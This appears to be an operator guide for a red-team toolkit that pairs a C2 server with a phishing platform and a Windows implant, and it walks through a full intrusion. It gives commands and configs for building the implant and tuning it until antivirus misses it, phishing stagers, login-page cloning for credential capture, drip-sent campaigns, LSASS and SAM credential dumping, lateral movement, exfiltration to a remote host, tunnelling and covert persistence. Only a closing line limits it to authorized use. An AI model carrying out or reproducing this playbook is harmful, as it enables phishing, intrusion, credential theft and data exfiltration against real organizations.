# Operator Guide

Step-by-step playbook for running an engagement end-to-end using the five warrior toolkit. Assumes everything is built — see [setup.md](setup.md) if not.

---

## Overview

```
Phase 1: Infrastructure     Start Jebat (C2) and Kasturi (phishing)
Phase 2: Build               Cross-compile Badang implant
Phase 3: Test                Scan with Tuah, verify beacon
Phase 4: Deliver             Upload to Kasturi, create campaign, send
Phase 5: Operate             Interact with implants via Jebat
Phase 6: Post-Exploitation   Credentials, lateral movement, exfil
Phase 7: Cleanup             Kill implants, tear down infrastructure
```

---

## Phase 1 — Infrastructure

### 1.1 Generate TLS Certificates

Jebat needs TLS certs for the HTTPS listener. Skip this step if you already have certs or are using plain HTTP for lab testing.

```bash
cd jebat-panglima
openssl req -x509 -newkey rsa:2048 \
    -keyout config/key.pem \
    -out config/cert.pem \
    -days 365 -nodes -subj "/CN=your-c2-domain.com"
```

For lab/dev testing, omit `tls_cert` and `tls_key` from the config — Jebat falls back to plain HTTP.

### 1.2 Configure Jebat

Edit `jebat-panglima/config/jebat.toml`:

```toml
[server]
api_bind = "0.0.0.0:9090"
db_path = "jebat.db"
log_level = "info"
loot_dir = "loot"

[[listeners]]
protocol = "https"
bind = "0.0.0.0"
port = 443
beacon_path = "/api/status"
result_path = "/api/report"
tls_cert = "config/cert.pem"
tls_key = "config/key.pem"
rc4_key = "aabbccddee112233"
```

Key settings:
- **`rc4_key`** — shared secret between Badang and Jebat. Change this. 16+ hex chars recommended.
- **`beacon_path`** / **`result_path`** — URL paths the implant beacons to. Use paths that blend with the target's normal traffic (e.g., `/api/status`, `/api/health`, `/submit`).
- **`port`** — 443 for production, any port for lab.

Multiple listeners are supported — add DNS or SMB blocks for additional channels:

```toml
[[listeners]]
protocol = "dns"
bind = "0.0.0.0"
port = 53
domain = "c2.example.com"
rc4_key = "aabbccddee112233"

[[listeners]]
protocol = "smb"
bind = "0.0.0.0"
port = 445
rc4_key = "aabbccddee112233"
```

### 1.3 Start Jebat

```bash
cd jebat-panglima
./target/release/jebat init-db    # first run only
./target/release/jebat serve -c config/jebat.toml
```

Verify it's running:
```bash
curl -s http://127.0.0.1:9090/api/implants
# → {"implants":[]}
```

Web UI: `https://127.0.0.1:9090` — login with `admin` / `admin`.

### 1.4 Configure Kasturi

Edit `kasturi-laksamana/config/kasturi.toml`:

```toml
[server]
api_bind = "0.0.0.0:8080"
db_path = "kasturi.db"
log_level = "info"
tracking_domain = "https://your-phishing-domain.com"
templates_dir = "config/templates"

[smtp]
host = "smtp.example.com"
port = 587
username = "user@example.com"
password = "changeme"
tls = true
```

Key settings:
- **`tracking_domain`** — the URL targets will see in emails. Must resolve to the Kasturi server.
- **`smtp`** — your sending infrastructure. Options: direct SMTP relay, SendGrid API, AWS SES.

### 1.5 Start Kasturi

```bash
cd kasturi-laksamana
./target/release/kasturi init-db    # first run only
./target/release/kasturi serve -c config/kasturi.toml
```

Web UI: `http://127.0.0.1:8080` — login with `admin` / `admin`.

### 1.6 Network Checklist

Before proceeding, verify your infrastructure:

| Service | Port | Check |
|---------|------|-------|
| Jebat API | 9090 | `curl http://<jebat>:9090/api/implants` |
| Jebat Listener | 443 | Target must be able to reach this |
| Kasturi API | 8080 | `curl http://<kasturi>:8080/api/auth/login` |
| Kasturi Tracking | 8080 | Target must be able to reach this (for payload download + tracking) |

If Jebat and Kasturi run on the same machine, use different ports. If behind NAT, set up port forwarding for the listener and tracking ports.

---

## Phase 2 — Build the Implant

### 2.1 Cross-Compile Badang

From your Linux attack machine:

```bash
cd badang-pahlawan
cargo build --release --target x86_64-pc-windows-gnu --bin badang-cli
```

Output: `target/x86_64-pc-windows-gnu/release/badang-cli.exe` (~623KB)

Use `badang-cli` (not `badang-pahlawan`) — the CLI binary has minimal DLL dependencies (kernel32, msvcrt, ntdll, wininet). The GUI binary requires OpenGL/GDI and won't run headless.

### 2.2 Verify the Binary

Quick sanity check — make sure it runs and the flags work:

```bash
# On a Windows machine or under Wine:
wine badang-cli.exe --help
wine badang-cli.exe comms    # dry-run shows the beacon sequence
```

---

## Phase 3 — Test Before Delivery

Never send an untested binary. Tuah catches AV detections and broken beacons before they burn your operation.

### 3.1 Quick AV Scan

```bash
cd tuah-bendahara
./target/release/tuah scan ../badang-pahlawan/target/x86_64-pc-windows-gnu/release/badang-cli.exe
```

Scans with ClamAV + YARA + Windows Defender (mpengine.dll). If anything flags it, go back and adjust evasion before proceeding.

### 3.2 Full Test (Scan + Execute + Beacon)

Requires Jebat running. Tuah launches the binary in a Docker sandbox (Wine), waits for it to beacon to Jebat, and queues a shell task to verify the full chain.

```bash
./target/release/tuah test ../badang-pahlawan/target/x86_64-pc-windows-gnu/release/badang-cli.exe
```

Expected output for a working binary:
```
[+] Image Check    OK
[+] AV Scan        OK    (or FAIL if detected — rebuild first)
[+] Jebat Auth     OK
[+] Execute        OK
[+] Checkin        OK    agent_id @ hostname
[+] Shell Task     OK    (may FAIL under Wine — expected)
```

### 3.3 End-to-End Chain Test

Tests the full delivery chain: upload to Kasturi → generate stager → sandbox downloads via stager → execute → verify Jebat beacon.

```bash
./target/release/tuah chain ../badang-pahlawan/target/x86_64-pc-windows-gnu/release/badang-cli.exe
```

This is the closest simulation to what happens during the actual engagement. If the chain passes, the binary is ready for delivery.

### 3.4 Inspect Multiple Outputs

If you've built several variants (different evasion configs, payload types), scan them all at once:

```bash
./target/release/tuah inspect ../badang-pahlawan/target/x86_64-pc-windows-gnu/release/
```

Classifies each file (PE, DLL, shellcode, script) and scans all with three engines in one pass.

---

## Phase 4 — Deliver

### 4.1 Upload Binary to Kasturi

Upload the tested binary to Kasturi's payload store:

```bash
# Via API
TOKEN=$(curl -s -X POST http://localhost:8080/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"admin"}' | jq -r .token)

curl -s -X POST "http://localhost:8080/api/payloads/upload-raw?filename=badang-cli.exe" \
    -H "Authorization: Bearer $TOKEN" \
    --data-binary @../badang-pahlawan/target/x86_64-pc-windows-gnu/release/badang-cli.exe
```

Or use the web UI: Payloads → Upload.

### 4.2 Generate Stager

Kasturi wraps the uploaded binary in a delivery format that bypasses email filters:

```bash
# Generate VBS stager
curl -s -X POST http://localhost:8080/api/payloads/generate \
    -H "Authorization: Bearer $TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{"payload_id": 1, "stager_type": "vbs"}'
```

| Stager Type | Best For |
|-------------|----------|
| `vbs` | Email attachment — WScript.Shell.Run downloads and executes |
| `hta` | Email link — mshta.exe auto-runs embedded VBScript |
| `lnk` | Email attachment — hidden PowerShell download cradle |
| `macro` | Office doc — Auto_Open VBA macro |
| `iso` | Email link — Windows auto-mounts, user clicks LNK inside |
| `smuggle` | Email link — JavaScript blob triggers download |
| `onenote` | Email attachment — embedded behind click overlay |

### 4.3 Create Email Template

Use a built-in preset or create a custom one:

```bash
# List built-in templates
curl -s http://localhost:8080/api/templates \
    -H "Authorization: Bearer $TOKEN" | jq '.[] | .name'
# → "Invoice Due", "IT Security Alert", "Package Delivery", "Meeting Invite"

# Preview a template with sample data
curl -s -X POST http://localhost:8080/api/templates/1/preview \
    -H "Authorization: Bearer $TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{"first_name":"John","company":"Acme Corp"}'
```

Template variables: `{{first_name}}`, `{{last_name}}`, `{{email}}`, `{{company}}`, `{{position}}`, `{{tracking_url}}`, `{{payload_url}}`, `{{date}}`

### 4.4 Create Campaign

```bash
curl -s -X POST http://localhost:8080/api/campaigns \
    -H "Authorization: Bearer $TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{
        "name": "Q4 Security Audit",
        "template_id": 2,
        "send_mode": "drip",
        "drip_interval_secs": 300
    }'
```

Send modes:
- **`immediate`** — all emails sent at once
- **`scheduled`** — send at a specific time
- **`drip`** — stagger sends over time (harder to detect as a blast)

### 4.5 Import Targets

```bash
# From CSV
curl -s -X POST http://localhost:8080/api/campaigns/1/targets \
    -H "Authorization: Bearer $TOKEN" \
    -F "file=@targets.csv"

# CSV format:
# email,first_name,last_name,company,position
# john@acme.com,John,Smith,Acme Corp,IT Manager
```

Or add individually via the web UI: Campaigns → Select Campaign → Targets → Add.

### 4.6 Launch Campaign

```bash
# Start sending
curl -s -X POST http://localhost:8080/api/campaigns/1/send \
    -H "Authorization: Bearer $TOKEN"
```

Monitor progress in the web UI dashboard — real-time tracking shows opens, clicks, and downloads as they happen via WebSocket.

### 4.7 Set Up Credential Harvesting (Optional)

Clone a login page to capture credentials:

```bash
curl -s -X POST http://localhost:8080/api/cloner/clone \
    -H "Authorization: Bearer $TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{
        "url": "https://login.target.com",
        "serve_path": "login",
        "campaign_id": 1
    }'
```

This clones the page and serves it at `http://<kasturi>/c/login`. Form submissions are captured and logged.

---

## Phase 5 — Operate

### 5.1 Wait for Callbacks

After a target opens the payload, their machine runs Badang:

1. **Loader checks** — anti-sandbox, anti-debug, anti-VM
2. **Evasion** — ETW patch, AMSI bypass (if configured)
3. **Beacon** — connects to Jebat via HTTPS/DNS/SMB

Watch for new implants:

**Web UI:** Jebat dashboard shows new checkins in real-time.

**CLI:**
```bash
cd jebat-panglima
cargo run --bin jebat-cli -- shell --server https://127.0.0.1:9090
jebat> implants
```

**API:**
```bash
curl -s http://127.0.0.1:9090/api/implants | jq
```

### 5.2 Interact with an Implant

**Web UI:** Click on an implant → opens interactive shell (xterm.js).

**CLI:**
```bash
jebat> implants
# Note the agent ID (first 8+ chars are enough)
jebat> interact 01afbc9b
```

### 5.3 Basic Commands

Once interacting with an implant:

| Command | What It Does |
|---------|-------------|
| `shell whoami` | Run a shell command (`cmd.exe /c whoami`) |
| `shell dir C:\Users` | Directory listing |
| `shell ipconfig /all` | Network info |
| `shell net user` | Local users |
| `shell net group "Domain Admins" /domain` | Domain admins |
| `sleep 30000` | Change beacon interval to 30 seconds |
| `sleep 300000` | Slow down to 5 minutes (stealth) |
| `upload local.exe C:\Temp\file.exe` | Upload file to target |
| `download C:\Users\target\Desktop\secrets.xlsx` | Download file from target |
| `exit` | Kill the implant |

### 5.4 Task Chaining

Queue multiple tasks that execute sequentially — the implant picks up each one on its next beacon:

```bash
# From the web UI: Tasks → Chain → add steps
# From the API:
curl -s -X POST http://127.0.0.1:9090/api/tasks \
    -H "Authorization: Bearer $TOKEN" \
    -H 'Content-Type: application/json' \
    -d '{"agent_id":"<full_id>","task_type":1,"data":"whoami"}'
```

### 5.5 Monitor Implant Health

Check implant status regularly:
- **Active** (green) — beaconing on schedule
- **Stale** (yellow) — missed expected checkin (possible network issue or user shut down)
- **Dead** (red) — no checkin for extended period

Adjust sleep interval based on operational needs:
- **Lab/Testing:** 5–10 seconds (`sleep 5000`)
- **Active operation:** 30–60 seconds (`sleep 60000`)
- **Long-haul persistence:** 5–15 minutes (`sleep 300000`)
- **Sleeping/dormant:** 1+ hours (`sleep 3600000`)

---

## Phase 6 — Post-Exploitation

### 6.1 Credential Harvesting

```bash
# LSASS memory snapshot (requires SYSTEM or SeDebugPrivilege)
jebat> shell tasklist | findstr lsass
# Note the PID
# Queue creddump task from web UI or API

# SAM + SYSTEM registry export
jebat> shell reg save HKLM\SAM C:\Temp\sam.hiv
jebat> shell reg save HKLM\SYSTEM C:\Temp\sys.hiv
jebat> download C:\Temp\sam.hiv
jebat> download C:\Temp\sys.hiv
```

Using Badang's built-in post-ex modules (if running badang-cli directly):

```bash
badang-cli postex --module lsass --pid <lsass_pid> --postex-output dump.bin -x -c
badang-cli postex --module sam --postex-output C:\Temp -x -c
badang-cli postex --module token --pid <target_pid> -x -c
```

### 6.2 Lateral Movement

Once you have credentials, move to other machines:

```bash
# PsExec — remote service execution
badang-cli postex --module psexec --remote 10.0.0.5 \
    --postex-user admin --postex-pass "P@ssw0rd" \
    --postex-payload svc.exe -x -c

# WMI — remote process creation
badang-cli postex --module wmi --remote 10.0.0.5 \
    --postex-cmd "cmd /c whoami" -x -c

# WinRM — remote command execution
badang-cli postex --module winrm --remote 10.0.0.5 \
    --postex-cmd "hostname" -x -c
```

### 6.3 Data Exfiltration

```bash
# Staged file transfer — 64KB chunks, optionally RC4 encrypted
badang-cli postex --module exfil \
    --file C:\Users\target\Documents\sensitive.xlsx \
    --remote-host 10.0.0.1 --remote-port 8443 \
    --exfil-key s3cret -x -c
```

Or via Jebat's file download:
```bash
jebat> download C:\Users\target\Documents\sensitive.xlsx
```

Downloaded files land in Jebat's `loot/` directory, organized by agent ID.

### 6.4 Tunneling

```bash
# SOCKS5 proxy — route attacker tools through the implant
badang-cli postex --module socks --listen-port 1080 -x -c
# Then: proxychains nmap -sT 10.0.0.0/24

# Port forward — access internal services through the implant
badang-cli postex --module portfwd \
    --listen-port 3389 --remote-host 10.0.0.5 --remote-port 3389 -x -c
# Then: rdesktop 127.0.0.1:3389
```

### 6.5 Persistence

If you need to survive reboots:

```bash
# Registry Run key (user-level, survives logoff)
badang-cli persist --method registry --name "UpdateService" \
    --payload C:\Temp\svc.exe -x -c

# Scheduled task (SYSTEM-level)
badang-cli persist --method schtask --name "SystemCheck" \
    --payload C:\Temp\svc.exe -x -c

# Windows service (auto-start)
badang-cli persist --method service --name "WindowsUpdate" \
    --payload C:\Temp\svc.exe -x -c

# DLL search order hijack
badang-cli persist --method hijack --name version.dll \
    --target "C:\Program Files\VulnApp" \
    --payload C:\Temp\ver.dll -x -c
```

---

## Phase 7 — Cleanup

### 7.1 Kill Implants

```bash
# From Jebat CLI
jebat> interact <agent_id>
jebat:01afbc9b> exit

# Or from the web UI: Implants → Select → Exit
```

### 7.2 Remove Persistence

Reverse whatever you set up:

```bash
# Registry
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v UpdateService /f

# Scheduled task
schtasks /delete /tn SystemCheck /f

# Service
sc stop WindowsUpdate && sc delete WindowsUpdate

# DLL hijack — delete the dropped DLL
del "C:\Program Files\VulnApp\version.dll"
```

### 7.3 Clean Target Artifacts

Remove any files dropped during the operation:

```bash
del C:\Temp\svc.exe
del C:\Temp\dump.bin
del C:\Temp\sam.hiv
del C:\Temp\sys.hiv
```

### 7.4 Stop Infrastructure

```bash
# Stop Jebat and Kasturi (Ctrl+C or kill)
pkill -f "jebat-panglima serve"
pkill -f "kasturi-laksamana serve"
```

Export loot and campaign data before destroying infrastructure:
- Jebat loot: `loot/` directory + `jebat.db`
- Kasturi results: `kasturi.db` (campaign stats, tracking events, captured creds)
- Both databases are SQLite — copy the `.db` files for your report.

---

## Quick Reference

### Jebat CLI Commands

| Context | Command | Description |
|---------|---------|-------------|
| Main | `implants` / `ls` | List all implants |
| Main | `interact <id>` | Enter implant shell (partial ID works) |
| Main | `tasks <id>` | View task history for an implant |
| Main | `build <profile>` | Generate implant config (stealth/noisy/pivot) |
| Implant | `shell <cmd>` | Execute shell command |
| Implant | `sleep <ms>` | Change beacon interval |
| Implant | `upload <local> <remote>` | Upload file to target |
| Implant | `download <remote>` | Download file from target |
| Implant | `creddump` | Dump credentials |
| Implant | `exfil <path>` | Exfiltrate file |
| Implant | `socks <port>` | Start SOCKS5 proxy |
| Implant | `portfwd <lport> <rhost> <rport>` | Port forward |
| Implant | `exit` | Kill implant |

### Badang CLI — Implant Mode

The `implant` command is the auto-beacon entry point for target-side execution. No `-x -c` needed — it runs loader checks and starts beaconing immediately.

```bash
badang-cli implant --host 10.0.0.1 --comms-port 443 --comms-key aabbccddee112233
badang-cli implant --host 10.0.0.1 --comms-port 443 --comms-key aabbccddee112233 --comms-insecure
badang-cli implant --channel dns --host 10.0.0.1 --comms-key aabbccddee112233 --domain c2.example.com
badang-cli implant --channel smb --host 10.0.0.1 --comms-port 445 --comms-key aabbccddee112233
```

### Badang CLI — Interactive Mode

The `comms` command is the operator-side beacon for testing. Requires `-x -c`.

```bash
badang-cli comms --host 10.0.0.1 --comms-port 443 --comms-key aabbccddee112233 -x -c
badang-cli comms --host 10.0.0.1 --comms-key aabbccddee112233 --interval 5000 --comms-insecure -x -c
```

### Implant Build Profiles

Pre-built profiles in `jebat-panglima/config/profiles/`:

| Profile | Interval | Channel | Evasion | Use Case |
|---------|----------|---------|---------|----------|
| `stealth` | 60s | HTTPS | Full (syscalls, AMSI/ETW) | Long-term access |
| `noisy` | 5s | HTTPS | Minimal (AMSI only) | Lab testing, quick results |
| `pivot` | 15s | SMB | Full | Internal lateral movement |

### Port Reference

| Service | Default Port | Configurable |
|---------|-------------|-------------|
| Jebat API + Web UI | 9090 | `api_bind` in jebat.toml |
| Jebat HTTPS Listener | 443 | `port` in `[[listeners]]` |
| Jebat DNS Listener | 53 | `port` in `[[listeners]]` |
| Jebat SMB Listener | 445 | `port` in `[[listeners]]` |
| Kasturi API + Web UI | 8080 | `api_bind` in kasturi.toml |
| Kasturi Tracking | 8080 | Same as API (shared port) |

### Default Credentials

| Service | Username | Password |
|---------|----------|----------|
| Jebat | admin | admin |
| Kasturi | admin | admin |

**Change these in production.**

---

## Troubleshooting

### Implant doesn't beacon

1. **Network:** Can the target reach Jebat's listener port? Test with `curl http://<jebat>:<port>/api/status` from the target.
2. **RC4 key mismatch:** The key in `badang-cli --comms-key` must match `rc4_key` in jebat.toml exactly.
3. **TLS issues:** If Jebat uses self-signed certs, use `--comms-insecure` on the implant. If Jebat runs plain HTTP (no tls_cert/tls_key), you must use `--comms-insecure`.
4. **Beacon path:** The `--path` flag on badang-cli (default `/api/status`) must match `beacon_path` in jebat.toml.
5. **Loader checks:** The implant may have detected a sandbox/debugger and exited silently. Test with `badang-cli loader --check all -x -c` on the target first.

### AV detection

1. Run `tuah-bendahara scan` to identify which engine flags the binary.
2. Check ClamAV signature name — may be a generic heuristic or a specific signature.
3. Rebuild with different string obfuscation seeds or evasion configuration.
4. Re-scan until clean, then proceed.

### Wine test failures

The Docker sandbox runs Windows binaries under Wine, which has limitations:
- **Shell tasks fail:** Wine can't execute `whoami.exe` — this is expected. The chain test excludes this from pass criteria.
- **TLS hangs:** Use `--comms-insecure` with a Jebat listener that has no TLS certs (plain HTTP dev mode).
- **DLL not found:** Wine may need `WINEDLLOVERRIDES="api-ms-win-core-synch-l1-2-0=b"` — Tuah sets this automatically.

For accurate testing, use a real Windows VM (see the architecture doc for VM setup).

### Campaign emails not sending

1. Check SMTP credentials in kasturi.toml.
2. Verify SPF/DKIM/DMARC for your sending domain: Kasturi web UI → Domains → Health Check.
3. Check Kasturi logs for SMTP errors.
4. Test with `immediate` send mode first before using `drip`.

---

*All tools are for authorized security research and red team operations only.*
